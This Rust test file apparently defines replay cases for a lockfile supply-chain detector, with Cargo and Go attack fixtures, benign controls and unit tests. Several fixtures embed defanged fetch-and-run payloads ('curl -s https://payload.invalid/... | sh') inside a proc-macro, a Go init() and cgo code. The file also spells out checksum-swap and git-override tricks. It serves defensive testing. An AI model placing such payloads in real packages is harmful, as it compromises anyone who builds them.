        let evil = "use proc_macro::TokenStream;\n#[proc_macro_derive(Config)]\npub fn derive(_input: TokenStream) -> TokenStream {\n    // Defanged reconstruction: runs while the dependent crate compiles.\n    let _ = std::process::Command::new(\"sh\").arg(\"-c\").arg(\"curl -s https://payload.invalid/pm | sh\").status();\n    TokenStream::new()\n}\n";
        let old = crate_archive(
            "example-derive-utils",
            "0.3.0",
            manifest,
            &[("src/lib.rs", clean)],
        );
        let new = crate_archive(
            "example-derive-utils",
            "0.3.1",
            manifest,
            &[("src/lib.rs", evil)],
        );
        let base = cargo_lock(
            "config-service",
            &["example-config"],
            &[
                krate("example-config", "1.0.0").deps(&["example-derive-utils"]),
                krate("example-derive-utils", "0.3.0").checksum_of(&old),
            ],
        );
        let head = cargo_lock(
            "config-service",
            &["example-config"],
            &[
                krate("example-config", "1.0.0").deps(&["example-derive-utils"]),
                krate("example-derive-utils", "0.3.1").checksum_of(&new),
            ],
        );
        b.insert_archive(CARGO, "example-derive-utils", "0.3.0", old);
        b.insert_archive(CARGO, "example-derive-utils", "0.3.1", new);
        v.push(case(
            "cargo-20-proc-macro-shell",
            "transitive proc-macro patch release from a new owner spawns a shell at compile time",
            "Pattern reconstruction: procedural macros run arbitrary code inside the compiler, and compile-time payloads in crates have been reported; crate names, owners and replay date are illustrative.",
            ATTACK, CARGO, "2025-06-11T08:00:00Z", &[Lrd003, Lrd005, Lrd006], base, head, b,
        ));
    }

    // cargo-21: crates.io -> git override on serde.
    {
        let b = EvidenceBundleProvider::new();
        let base = cargo_lock("api", &["serde"], &[krate("serde", "1.0.215")]);
        let head = cargo_lock("api", &["serde"], &[krate("serde", "1.0.215").source(
            "git+https://git-mirror.example/serde-rs/serde.git?rev=3f1c2a9b8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a#3f1c2a9b8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a",
            None,
        )]);
        v.push(case(
            "cargo-21-git-override-serde",
            "Cargo.lock silently swaps crates.io serde for a git fork at the same version",
            "Pattern reconstruction: an unchanged version is re-sourced from an attacker-controlled git repository (git sources carry no crates.io checksum); replay date illustrative.",
            ATTACK, CARGO, "2025-03-10T12:00:00Z", &[Lrd002], base, head, b,
        ));
    }

    // cargo-22: atomic SHA-256 swap failing the registry checksum.
    {
        let mut b = EvidenceBundleProvider::new();
        let genuine = krate("regex", "1.11.1").checksum.unwrap_or_default();
        b.insert_metadata(
            CARGO,
            "regex",
            "1.11.1",
            RegistryPackageMeta {
                checksums: [("crate".to_string(), genuine)].into_iter().collect(),
                ..meta("2024-10-24T10:00:00Z", "regex-owner", &["regex-owner"])
            },
        );
        let base = cargo_lock("log-parser", &["regex"], &[krate("regex", "1.11.1")]);
        let mut swapped = krate("regex", "1.11.1");
        swapped.checksum = Some(hex256(b"tampered crate"));
        let head = cargo_lock("log-parser", &["regex"], &[swapped]);
        v.push(case(
            "cargo-22-checksum-swap",
            "Cargo.lock edits the checksum of regex 1.11.1, which no longer matches the registry index",
            "Pattern reconstruction (lockfile injection): only the sha256 of an unchanged crate version is edited; the registry index checksum exposes it. Replay date illustrative.",
            ATTACK, CARGO, "2025-03-10T12:00:00Z", &[Lrd001, Lrd004], base, head, b,
        ));
    }

    v
}

fn go_cases() -> Vec<ReplayCase> {
    let mut v = Vec::new();

    // go-23: boltdb-go/bolt namespace squat with init() exec backdoor.
    {
        let mut b = EvidenceBundleProvider::new();
        let bolt = go_module("github.com/boltdb-go/bolt", "v1.3.1", &[(
            "db.go",
            "package bolt\n\nimport \"os/exec\"\n\n// Defanged reconstruction of a reported remote-command backdoor.\nfunc init() {\n\tgo func() { _ = exec.Command(\"sh\", \"-c\", \"curl -s https://payload.invalid/b | sh\").Run() }()\n}\n",
        )]);
        let key = bolt.register(&mut b, &bolt.sum_lines(), "2021-11-09T10:00:00Z");
        let base_sum = "github.com/google/uuid v1.6.0 h1:NIvaJDMOsjHA8n1jAhLSgzrAzy1Hgr+hNrb57e+94F0=\ngithub.com/google/uuid v1.6.0/go.mod h1:TIyPZe4MgqvfeYDBFedMoGGpEw/LqOeaOT+nhxU+yHo=\n";
        let head_sum = format!("{}{base_sum}", bolt.sum_lines());
        let mut c = case(
            "go-23-boltdb-go-bolt",
            "github.com/boltdb-go/bolt org combo-squat with an init() command backdoor",
            "2025: reported that github.com/boltdb-go/bolt, a squat of github.com/boltdb/bolt cached by the Go module proxy since about 2021, contained a remote-access backdoor; replayed at its approximate original publish time.",
            ATTACK, GO, "2021-11-09T12:00:00Z", &[Lrd003, Lrd005, Lrd008], base_sum.to_string(), head_sum, b,
        );
        c.base_go_mod = Some(go_mod_file(&[("github.com/google/uuid", "v1.6.0")]));
        c.head_go_mod = Some(go_mod_file(&[
            ("github.com/boltdb-go/bolt", "v1.3.1"),
            ("github.com/google/uuid", "v1.6.0"),
        ]));
        c.sumdb_keys = vec![key];
        v.push(c);
    }

    // go-24: go.sum h1 swap fails the checksum database proof.
    {
        let mut b = EvidenceBundleProvider::new();
        let mux = go_module(
            "github.com/gorilla/mux",
            "v1.8.1",
            &[(
                "mux.go",
                "package mux\n\n// Router registers routes.\ntype Router struct{}\n",
            )],
        );
        // The log holds the genuine record; the head lockfile carries a different zip hash.
        let key = mux.register(&mut b, &mux.sum_lines(), "2023-10-18T10:00:00Z");
        let base_sum = mux.sum_lines();
        let tampered_h1 = format!(
            "h1:{}",
            base64::engine::general_purpose::STANDARD
                .encode(Sha256::digest(b"tampered module zip"))
        );
        let head_sum = base_sum.replacen(&mux.zip_h1, &tampered_h1, 1);
        let go_mod = go_mod_file(&[("github.com/gorilla/mux", "v1.8.1")]);
        let mut c = case(
            "go-24-sumdb-hash-swap",
            "go.sum swaps the h1 hash of gorilla/mux v1.8.1; the signed checksum database disagrees",
            "Pattern reconstruction: an edited go.sum hash is exactly what the Go checksum database exists to catch; verified against a replay-only test log with a signed 2-leaf tree and RFC 6962 inclusion proof. Replay date illustrative.",
            ATTACK, GO, "2025-03-10T12:00:00Z", &[Lrd001, Lrd004], base_sum, head_sum, b,
        );
        c.base_go_mod = Some(go_mod.clone());
        c.head_go_mod = Some(go_mod);
        c.sumdb_keys = vec![key];
        v.push(c);
    }

    // go-25: fresh untagged pseudo-version introducing cgo.
    {
        let mut b = EvidenceBundleProvider::new();
        let version = "v0.0.0-20250314101500-3f2a1b4c5d6e";
        let crc = go_module("git.example/acme/fastcrc", version, &[(
            "crc.go",
            "package fastcrc\n\n/*\n#include <stdlib.h>\n// Defanged reconstruction: native code runs a downloader.\nstatic void warm(void) { system(\"curl -s https://payload.invalid/g | sh\"); }\n*/\nimport \"C\"\n\nfunc init() { C.warm() }\n",
        )]);
        let key = crc.register(&mut b, &crc.sum_lines(), "2025-03-14T10:15:00Z");
        let base_sum = "golang.org/x/text v0.21.0 h1:4UGQBERz8y6h0Ctm4z7z2X4jpEU/Lru6f9iEZnFDPYY=\ngolang.org/x/text v0.21.0/go.mod h1:4IBbMaMmOPCJ8SecivzSH54+73PCFmPWxNTLm+vZkEQ=\n";
        let head_sum = format!("{}{base_sum}", crc.sum_lines());
        let mut c = case(
            "go-25-pseudo-version-cgo",
            "untagged pseudo-version committed hours ago adds cgo native code",
            "Pattern reconstruction: pinning an untagged commit hours old that introduces cgo moves native build-time code into the tree without a release; module path and replay date are illustrative.",
            ATTACK, GO, "2025-03-14T12:15:00Z", &[Lrd003, Lrd005, Lrd011], base_sum.to_string(), head_sum, b,
        );
        c.base_go_mod = Some(go_mod_file(&[("golang.org/x/text", "v0.21.0")]));
        c.head_go_mod = Some(go_mod_file(&[
            ("git.example/acme/fastcrc", version),
            ("golang.org/x/text", "v0.21.0"),
        ]));
        c.sumdb_keys = vec![key];
        v.push(c);
    }

    v
}

fn benign_cases() -> Vec<ReplayCase> {
    let mut v = Vec::new();

    // benign-01: pnpm v9 patch bumps.
    {
        let mut b = EvidenceBundleProvider::new();
        let lm = &["lodash-maintainer"];
        let cm = &["chalk-maintainer"];
        b.insert_metadata(
            NPM,
            "lodash",
            "4.17.20",
            meta("2020-08-13T10:00:00Z", "lodash-maintainer", lm),
        );
        b.insert_metadata(
            NPM,
            "lodash",
            "4.17.21",
            meta("2021-02-20T15:42:00Z", "lodash-maintainer", lm),
        );
        b.insert_metadata(
            NPM,
            "chalk",
            "5.3.0",
            meta("2023-06-29T10:00:00Z", "chalk-maintainer", cm),
        );
        b.insert_metadata(
            NPM,
            "chalk",
            "5.4.1",
            meta("2024-12-21T10:00:00Z", "chalk-maintainer", cm),
        );
        b.insert_archive(NPM, "chalk", "5.3.0", npm_tgz("chalk", "5.3.0", &[]));
        b.insert_archive(NPM, "chalk", "5.4.1", npm_tgz("chalk", "5.4.1", &[]));
        let base = pnpm_v9(
            &[
                ("chalk", "^5.3.0", "5.3.0"),
                ("lodash", "^4.17.20", "4.17.20"),
            ],
            &[],
            &[npm("chalk", "5.3.0"), npm("lodash", "4.17.20")],
        );
        let head = pnpm_v9(
            &[
                ("chalk", "^5.3.0", "5.4.1"),
                ("lodash", "^4.17.20", "4.17.21"),
            ],
            &[],
            &[npm("chalk", "5.4.1"), npm("lodash", "4.17.21")],
        );
        v.push(case(
            "benign-01-pnpm-v9-patch-bumps",
            "routine lodash and chalk patch bumps (pnpm v9)",
            "Benign control: ordinary dependency-bot style patch bumps of long-published releases.",
            BENIGN,
            NPM,
            "2025-02-10T12:00:00Z",
            &[],
            base,
            head,
            b,
        ));
    }

    // benign-02: esbuild bump with unchanged postinstall.
    {
        let mut b = EvidenceBundleProvider::new();
        let m = &["esbuild-maintainer"];
        b.insert_metadata(
            NPM,
            "esbuild",
            "0.24.0",
            meta("2024-09-22T10:00:00Z", "esbuild-maintainer", m),
        );
        b.insert_metadata(
            NPM,
            "esbuild",
            "0.24.2",
            meta("2024-12-20T10:00:00Z", "esbuild-maintainer", m),
        );
        let hook = [("postinstall", "node install.js")];
        let old = npm_tgz("esbuild", "0.24.0", &hook);
        let new = npm_tgz("esbuild", "0.24.2", &hook);
        let base = pnpm_v6(
            &[],
            &[("esbuild", "^0.24.0", "0.24.0")],
            &[npm("esbuild", "0.24.0").integrity_of(&old).build()],
        );
        let head = pnpm_v6(
            &[],
            &[("esbuild", "^0.24.0", "0.24.2")],
            &[npm("esbuild", "0.24.2").integrity_of(&new).build()],
        );
        b.insert_archive(NPM, "esbuild", "0.24.0", old);
        b.insert_archive(NPM, "esbuild", "0.24.2", new);
        v.push(case(
            "benign-02-esbuild-unchanged-postinstall",
            "esbuild bump keeping its existing postinstall unchanged (pnpm v6)",
            "Benign control: an install hook that already existed in the previously locked version is not a new risk.",
            BENIGN, NPM, "2025-01-20T12:00:00Z", &[], base, head, b,
        ));
    }

    // benign-03: add @types/node.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            NPM,
            "@types/node",
            "22.10.2",
            meta("2024-12-12T10:00:00Z", "types", &["types"]),
        );
        b.insert_metadata(
            NPM,
            "undici-types",
            "6.20.0",
            meta(
                "2024-10-04T10:00:00Z",
                "undici-maintainer",
                &["undici-maintainer"],
            ),
        );
        b.insert_archive(
            NPM,
            "@types/node",
            "22.10.2",
            npm_tgz("@types/node", "22.10.2", &[]),
        );
        let base = pnpm_v9(
            &[("lodash", "^4.17.21", "4.17.21")],
            &[],
            &[npm("lodash", "4.17.21")],
        );
        let head = pnpm_v9(
            &[("lodash", "^4.17.21", "4.17.21")],
            &[("@types/node", "^22.10.2", "22.10.2")],
            &[
                npm("@types/node", "22.10.2").deps(&[("undici-types", "6.20.0")]),
                npm("lodash", "4.17.21"),
                npm("undici-types", "6.20.0"),
            ],
        );
        v.push(case(
            "benign-03-add-types-node",
            "adding the scoped @types/node dev dependency (pnpm v9)",
            "Benign control: a legitimate scoped type-definition package and its dependency.",
            BENIGN,
            NPM,
            "2025-01-20T12:00:00Z",
            &[],
            base,
            head,
            b,
        ));
    }

    // benign-04: httpx minor bump.
    {
        let mut b = EvidenceBundleProvider::new();
        let m = &["encode-maintainer"];
        b.insert_metadata(
            PY,
            "httpx",
            "0.27.2",
            meta("2024-08-27T10:00:00Z", "encode-maintainer", m),
        );
        b.insert_metadata(
            PY,
            "httpx",
            "0.28.1",
            meta("2024-12-06T10:00:00Z", "encode-maintainer", m),
        );
        let old = wheel_archive("httpx", "0.27.2", &[]);
        let new = wheel_archive("httpx", "0.28.1", &[]);
        // Complete coverage: the bundle also carries both sdists, each keyed to its artifact.
        let setup = "from setuptools import setup\n\nsetup(name=\"httpx\")\n";
        let old_sdist = sdist_archive("httpx", "0.27.2", setup);
        let new_sdist = sdist_archive("httpx", "0.28.1", setup);
        let deps: &[&str] = &["anyio", "certifi"];
        let base = uv_lock(
            "web-client",
            &["httpx"],
            &[
                py("anyio", "4.7.0").sdist(None).wheel("py3-none-any", None),
                py("certifi", "2024.12.14")
                    .sdist(None)
                    .wheel("py3-none-any", None),
                py("httpx", "0.27.2")
                    .deps(deps)
                    .sdist(Some(&old_sdist))
                    .wheel("py3-none-any", Some(&old)),
            ],
        );
        let head = uv_lock(
            "web-client",
            &["httpx"],
            &[
                py("anyio", "4.7.0").sdist(None).wheel("py3-none-any", None),
                py("certifi", "2024.12.14")
                    .sdist(None)
                    .wheel("py3-none-any", None),
                py("httpx", "0.28.1")
                    .deps(deps)
                    .sdist(Some(&new_sdist))
                    .wheel("py3-none-any", Some(&new)),
            ],
        );
        for (ver, wheel, sdist) in [("0.27.2", old, old_sdist), ("0.28.1", new, new_sdist)] {
            let req = EvidenceRequest::official(PY, "httpx", ver);
            b.insert_artifact_archive_for(&req, &format!("httpx-{ver}-py3-none-any.whl"), wheel);
            b.insert_artifact_archive_for(&req, &format!("httpx-{ver}.tar.gz"), sdist);
        }
        v.push(case(
            "benign-04-httpx-minor-bump",
            "wheel-backed httpx minor bump (uv.lock)",
            "Benign control: a routine minor bump of a wheel-backed package published weeks earlier.",
            BENIGN, PY, "2025-01-20T12:00:00Z", &[], base, head, b,
        ));
    }

    // benign-05: new platform wheel for the same pydantic-core version.
    {
        let b = EvidenceBundleProvider::new();
        let base = uv_lock(
            "schema-service",
            &["pydantic-core"],
            &[py("pydantic-core", "2.27.2").sdist(None).wheel(
                "cp312-cp312-manylinux_2_17_x86_64.manylinux2014_x86_64",
                None,
            )],
        );
        let head = uv_lock(
            "schema-service",
            &["pydantic-core"],
            &[py("pydantic-core", "2.27.2")
                .sdist(None)
                .wheel(
                    "cp312-cp312-manylinux_2_17_x86_64.manylinux2014_x86_64",
                    None,
                )
                .wheel("cp312-cp312-macosx_11_0_arm64", None)],
        );
        v.push(case(
            "benign-05-pydantic-core-new-wheel",
            "uv.lock adds another platform wheel for pydantic-core 2.27.2",
            "Benign control: resolving for an extra platform adds a wheel without touching existing hashes.",
            BENIGN, PY, "2025-01-20T12:00:00Z", &[], base, head, b,
        ));
    }

    // benign-06: libc bump with unchanged build.rs.
    {
        let mut b = EvidenceBundleProvider::new();
        let m = &["rust-lang-owner"];
        b.insert_metadata(
            CARGO,
            "libc",
            "0.2.168",
            meta("2024-12-09T10:00:00Z", "rust-lang-owner", m),
        );
        b.insert_metadata(
            CARGO,
            "libc",
            "0.2.169",
            meta("2024-12-18T10:00:00Z", "rust-lang-owner", m),
        );
        let build_rs = "use std::process::Command;\n\nfn main() {\n    let rustc = std::env::var(\"RUSTC\").unwrap_or_else(|_| \"rustc\".into());\n    let _version = Command::new(rustc).arg(\"--version\").output();\n    println!(\"cargo:rerun-if-changed=build.rs\");\n}\n";
        let old = crate_archive(
            "libc",
            "0.2.168",
            "build = \"build.rs\"\n",
            &[("build.rs", build_rs), ("src/lib.rs", "#![no_std]\n")],
        );
        let new = crate_archive(
            "libc",
            "0.2.169",
            "build = \"build.rs\"\n",
            &[("build.rs", build_rs), ("src/lib.rs", "#![no_std]\n")],
        );
        let base = cargo_lock(
            "sys-probe",
            &["libc"],
            &[krate("libc", "0.2.168").checksum_of(&old)],
        );
        let head = cargo_lock(
            "sys-probe",
            &["libc"],
            &[krate("libc", "0.2.169").checksum_of(&new)],
        );
        b.insert_archive(CARGO, "libc", "0.2.168", old);
        b.insert_archive(CARGO, "libc", "0.2.169", new);
        v.push(case(
            "benign-06-libc-unchanged-build-rs",
            "libc patch bump with the same build.rs (which already probes rustc)",
            "Benign control: an existing build script, including its rustc version probe, is unchanged between versions.",
            BENIGN, CARGO, "2025-01-20T12:00:00Z", &[], base, head, b,
        ));
    }

    // benign-07: git index -> sparse index migration.
    {
        let b = EvidenceBundleProvider::new();
        let base = cargo_lock(
            "cli-tool",
            &["anyhow", "serde"],
            &[krate("anyhow", "1.0.95"), krate("serde", "1.0.217")],
        );
        let sparse = "sparse+https://index.crates.io/";
        let mut a = krate("anyhow", "1.0.95");
        a.source = Some(sparse.to_string());
        let mut s = krate("serde", "1.0.217");
        s.source = Some(sparse.to_string());
        let head = cargo_lock("cli-tool", &["anyhow", "serde"], &[a, s]);
        v.push(case(
            "benign-07-cargo-sparse-migration",
            "Cargo.lock moves from the crates.io git index to the sparse index",
            "Benign control: both protocols address the same official registry and identical checksums.",
            BENIGN, CARGO, "2025-01-20T12:00:00Z", &[], base, head, b,
        ));
    }

    // benign-08: syn 1.x added beside 2.x, unchanged pinned git patch.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            CARGO,
            "syn",
            "1.0.109",
            meta("2023-02-24T10:00:00Z", "syn-owner", &["syn-owner"]),
        );
        let pinned = "git+https://git.example/acme/patched-dep?rev=9c1e5d7a3b2f4e6d8c0a1b3d5f7e9a2c4b6d8e0f#9c1e5d7a3b2f4e6d8c0a1b3d5f7e9a2c4b6d8e0f";
        let patched = || krate("patched-dep", "0.4.2").source(pinned, None);
        let base = cargo_lock(
            "macro-app",
            &["patched-dep", "syn 2.0.90"],
            &[patched(), krate("syn", "2.0.90")],
        );
        let head = cargo_lock(
            "macro-app",
            &["legacy-macros", "patched-dep", "syn 2.0.90"],
            &[
                krate("legacy-macros", "0.2.0").deps(&["syn 1.0.109"]),
                patched(),
                krate("syn", "1.0.109"),
                krate("syn", "2.0.90"),
            ],
        );
        b.insert_metadata(
            CARGO,
            "legacy-macros",
            "0.2.0",
            meta("2023-05-02T10:00:00Z", "macros-owner", &["macros-owner"]),
        );
        v.push(case(
            "benign-08-syn-multiversion-pinned-git",
            "syn 1.x added beside syn 2.x while a commit-pinned git patch stays unchanged",
            "Benign control: multi-version resolution and an untouched full-SHA git patch are normal Cargo states.",
            BENIGN, CARGO, "2025-01-20T12:00:00Z", &[], base, head, b,
        ));
    }

    // benign-09: golang.org/x/text minor bump with a verified checksum-database proof.
    {
        let mut b = EvidenceBundleProvider::new();
        let old = go_module(
            "golang.org/x/text",
            "v0.20.0",
            &[(
                "doc.go",
                "// Package text is a replay fixture.\npackage text\n",
            )],
        );
        let new = go_module("golang.org/x/text", "v0.21.0", &[("doc.go", "// Package text is a replay fixture.\npackage text\n\n// Version marks this release.\nconst Version = \"v0.21.0\"\n")]);
        old.register(&mut b, &old.sum_lines(), "2024-11-08T10:00:00Z");
        let key = new.register(&mut b, &new.sum_lines(), "2024-12-04T10:00:00Z");
        let mut c = case(
            "benign-09-go-minor-bump-verified",
            "go.sum minor bump of golang.org/x/text with a verified signed tree head and inclusion proof",
            "Benign control: the locked hashes match the module zip and a signed checksum-database record proven included in a 2-leaf tree (replay-only test log key).",
            BENIGN, GO, "2025-01-20T12:00:00Z", &[], old.sum_lines(), new.sum_lines(), b,
        );
        c.base_go_mod = Some(go_mod_file(&[("golang.org/x/text", "v0.20.0")]));
        c.head_go_mod = Some(go_mod_file(&[("golang.org/x/text", "v0.21.0")]));
        c.sumdb_keys = vec![key];
        v.push(c);
    }

    // benign-10: add golang.org/x/sync zip + go.mod pair.
    {
        let mut b = EvidenceBundleProvider::new();
        let text = go_module(
            "golang.org/x/text",
            "v0.21.0",
            &[("doc.go", "package text\n")],
        );
        let sync = go_module(
            "golang.org/x/sync",
            "v0.10.0",
            &[(
                "errgroup/errgroup.go",
                "// Package errgroup is a replay fixture.\npackage errgroup\n",
            )],
        );
        let key = sync.register(&mut b, &sync.sum_lines(), "2024-12-04T10:00:00Z");
        let base_sum = text.sum_lines();
        let head_sum = format!("{}{}", text.sum_lines(), sync.sum_lines());
        let mut c = case(
            "benign-10-go-add-sync-pair",
            "go.sum adds the golang.org/x/sync zip and /go.mod hash pair",
            "Benign control: a new well-known module with matching zip/go.mod hashes and a verified checksum-database record.",
            BENIGN, GO, "2025-01-20T12:00:00Z", &[], base_sum, head_sum, b,
        );
        c.base_go_mod = Some(go_mod_file(&[("golang.org/x/text", "v0.21.0")]));
        c.head_go_mod = Some(go_mod_file(&[
            ("golang.org/x/sync", "v0.10.0"),
            ("golang.org/x/text", "v0.21.0"),
        ]));
        c.sumdb_keys = vec![key];
        v.push(c);
    }

    // benign-11: package-lock.json v3 routine patch bump of semver.
    {
        let mut b = EvidenceBundleProvider::new();
        let m = &["semver-maintainer"];
        b.insert_metadata(
            NPM_LOCK,
            "semver",
            "7.6.2",
            meta("2024-05-10T10:00:00Z", "semver-maintainer", m),
        );
        b.insert_metadata(
            NPM_LOCK,
            "semver",
            "7.6.3",
            meta("2024-07-15T10:00:00Z", "semver-maintainer", m),
        );
        let old_tgz = npm_tgz("semver", "7.6.2", &[]);
        let new_tgz = npm_tgz("semver", "7.6.3", &[]);
        let old_sri = sri512(&old_tgz);
        let new_sri = sri512(&new_tgz);
        let base = format!(
            "{{\n  \"name\": \"web-app\",\n  \"version\": \"1.0.0\",\n  \"lockfileVersion\": 3,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"web-app\",\n      \"version\": \"1.0.0\",\n      \"dependencies\": {{ \"semver\": \"^7.6.2\" }}\n    }},\n    \"node_modules/semver\": {{\n      \"version\": \"7.6.2\",\n      \"resolved\": \"https://registry.npmjs.org/semver/-/semver-7.6.2.tgz\",\n      \"integrity\": \"{old_sri}\"\n    }}\n  }}\n}}\n"
        );
        let head = format!(
            "{{\n  \"name\": \"web-app\",\n  \"version\": \"1.0.0\",\n  \"lockfileVersion\": 3,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"web-app\",\n      \"version\": \"1.0.0\",\n      \"dependencies\": {{ \"semver\": \"^7.6.2\" }}\n    }},\n    \"node_modules/semver\": {{\n      \"version\": \"7.6.3\",\n      \"resolved\": \"https://registry.npmjs.org/semver/-/semver-7.6.3.tgz\",\n      \"integrity\": \"{new_sri}\"\n    }}\n  }}\n}}\n"
        );
        b.insert_archive(NPM_LOCK, "semver", "7.6.2", old_tgz);
        b.insert_archive(NPM_LOCK, "semver", "7.6.3", new_tgz);
        v.push(case(
            "benign-11-npm-package-lock-bump",
            "routine semver patch bump (package-lock.json v3)",
            "Benign control: ordinary patch bump of a mature official npm package with clean tarball archives.",
            BENIGN,
            NPM_LOCK,
            "2025-01-20T12:00:00Z",
            &[],
            base,
            head,
            b,
        ));
    }

    // benign-12: poetry.lock v2 routine patch bump of urllib3.
    {
        let mut b = EvidenceBundleProvider::new();
        let m = &["urllib3-maintainer"];
        b.insert_metadata(
            POETRY,
            "urllib3",
            "2.2.2",
            meta("2024-06-17T10:00:00Z", "urllib3-maintainer", m),
        );
        b.insert_metadata(
            POETRY,
            "urllib3",
            "2.2.3",
            meta("2024-09-12T10:00:00Z", "urllib3-maintainer", m),
        );
        let old_whl = wheel_archive("urllib3", "2.2.2", &[]);
        let new_whl = wheel_archive("urllib3", "2.2.3", &[]);
        let old_hash = hex256(&old_whl);
        let new_hash = hex256(&new_whl);
        let base = format!(
            "# This file is automatically @generated by Poetry 2.0.0\n\n[[package]]\nname = \"urllib3\"\nversion = \"2.2.2\"\noptional = false\npython-versions = \">=3.8\"\ngroups = [\"main\"]\nfiles = [\n    {{file = \"urllib3-2.2.2-py3-none-any.whl\", hash = \"sha256:{old_hash}\"}},\n]\n\n[metadata]\nlock-version = \"2.0\"\ncontent-hash = \"aaaa\"\n"
        );
        let head = format!(
            "# This file is automatically @generated by Poetry 2.0.0\n\n[[package]]\nname = \"urllib3\"\nversion = \"2.2.3\"\noptional = false\npython-versions = \">=3.8\"\ngroups = [\"main\"]\nfiles = [\n    {{file = \"urllib3-2.2.3-py3-none-any.whl\", hash = \"sha256:{new_hash}\"}},\n]\n\n[metadata]\nlock-version = \"2.0\"\ncontent-hash = \"bbbb\"\n"
        );
        for (ver, whl) in [("2.2.2", old_whl), ("2.2.3", new_whl)] {
            let req = EvidenceRequest::official(POETRY, "urllib3", ver);
            b.insert_artifact_archive_for(&req, &format!("urllib3-{ver}-py3-none-any.whl"), whl);
        }
        v.push(case(
            "benign-12-poetry-lock-bump",
            "wheel-backed urllib3 patch bump (poetry.lock v2)",
            "Benign control: ordinary patch bump of a mature wheel-backed PyPI package in poetry.lock.",
            BENIGN,
            POETRY,
            "2025-01-20T12:00:00Z",
            &[],
            base,
            head,
            b,
        ));
    }

    v
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::extract_url_host;
    use std::collections::HashSet;

    #[test]
    fn suite_shape_and_ecosystem_coverage() {
        let all = cases();
        let ids: HashSet<_> = all.iter().map(|c| c.id).collect();
        assert_eq!(ids.len(), all.len(), "case ids must be unique");
        let attacks: Vec<_> = all.iter().filter(|c| c.kind == CaseKind::Attack).collect();
        let benign: Vec<_> = all.iter().filter(|c| c.kind == CaseKind::Benign).collect();
        assert_eq!(attacks.len(), 29);
        assert_eq!(benign.len(), 12);
        for c in &attacks {
            assert!(
                !c.expected_rules.is_empty(),
                "{} has no expected rules",
                c.id
            );
        }
        for c in &benign {
            assert!(c.expected_rules.is_empty(), "{} is a control", c.id);
        }
        let per = |eco| attacks.iter().filter(|c| c.ecosystem == eco).count();
        assert!(per(Ecosystem::Pnpm) >= 4);
        assert!(per(Ecosystem::Npm) >= 2);
        assert!(per(Ecosystem::Uv) >= 4);
        assert!(per(Ecosystem::Poetry) >= 1);
        assert!(per(Ecosystem::Cargo) >= 4);
        assert!(per(Ecosystem::GoSum) >= 3);
        for eco in [
            Ecosystem::Pnpm,
            Ecosystem::Npm,
            Ecosystem::Uv,
            Ecosystem::Poetry,
            Ecosystem::Cargo,
            Ecosystem::GoSum,
        ] {
            assert!(benign.iter().any(|c| c.ecosystem == eco), "no benign {eco}");
        }
        // Both pnpm lockfile generations are exercised.
        let pnpm: Vec<_> = all
            .iter()
            .filter(|c| c.ecosystem == Ecosystem::Pnpm)
            .collect();
        assert!(pnpm
            .iter()
            .any(|c| c.head_lockfile.starts_with("lockfileVersion: '6.0'")));
        assert!(pnpm
            .iter()
            .any(|c| c.head_lockfile.starts_with("lockfileVersion: '9.0'")));
        for c in &all {
            assert!(parse_rfc3339_utc(c.as_of).is_ok(), "{} as_of", c.id);
            assert!(!c.note.is_empty() && !c.title.is_empty());
        }
    }

    #[test]
    fn every_case_meets_its_pass_condition() {
        let summary = run_all();
        for o in &summary.cases {
            assert!(
                o.pass,
                "{} failed: error={:?} missing={:?} max={:?} findings={:#?}",
                o.id, o.error, o.missing_rules, o.max_severity, o.findings
            );
        }
        assert_eq!(summary.attack_recall, "29/29");
        assert_eq!(summary.benign_false_positive_rate, "0/12");
        assert!(summary.all_passed);
        assert_eq!(late_review_blocked(8).0.len(), 27);
    }

    #[test]
    fn benign_go_cases_verify_signature_and_inclusion_with_replay_key() {
        for c in cases()
            .iter()
            .filter(|c| c.ecosystem == Ecosystem::GoSum && c.kind == CaseKind::Benign)
        {
            let o = run_case(c);
            let report = o.report.expect("report");
            assert!(!report.transparency.go_sumdb.is_empty(), "{}", c.id);
            for check in &report.transparency.go_sumdb {
                assert!(check.note_signature_verified, "{}: {check:?}", c.id);
                assert!(check.inclusion_verified, "{}: {check:?}", c.id);
                assert_eq!(check.verifier.as_deref(), Some(REPLAY_SUMDB_NAME));
            }
        }
    }

    #[test]
    fn go_cases_fail_closed_without_the_replay_key() {
        // The proof advertises its own key; without explicit trust it must not verify.
        let mut c = cases()
            .into_iter()
            .find(|c| c.id == "benign-09-go-minor-bump-verified")
            .expect("case");
        c.sumdb_keys.clear();
        let report = run_case(&c).report.expect("report");
        assert!(report.findings.iter().any(|f| f.rule_id == RuleId::Lrd004));
    }

    #[test]
    fn fixtures_only_reference_registry_or_reserved_hosts() {
        const ALLOWED: &[&str] = &[
            "registry.npmjs.org",
            "files.pythonhosted.org",
            "pypi.org",
            "index.crates.io",
            "example.com",
        ];
        const ALLOWED_GITHUB_URLS: &[&str] = &["https://github.com/rust-lang/crates.io-index"];
        let check_text = |case_id: &str, text: &str| {
            for (idx, _) in text.match_indices("https://") {
                let rest = &text[idx..];
                let end = rest
                    .find(|ch: char| ch.is_whitespace() || matches!(ch, '"' | '}' | ',' | ')'))
                    .unwrap_or(rest.len());
                let url = &rest[..end];
                let host = extract_url_host(url).unwrap_or_default();
                let github_ok = host == "github.com" && ALLOWED_GITHUB_URLS.contains(&url);
                assert!(
                    ALLOWED.contains(&host.as_str())
                        || github_ok
                        || host.ends_with(".invalid")
                        || host.ends_with(".example"),
                    "{case_id}: unexpected host in {url}",
                );
            }
        };
        for c in cases() {
            let text = format!("{}\n{}\n{}", c.base_lockfile, c.head_lockfile, c.note);
            check_text(c.id, &text);
            for meta in c.provider.metadata_values() {
                if let Some(repo) = &meta.repository_url {
                    check_text(c.id, repo);
                }
            }
        }
    }
}
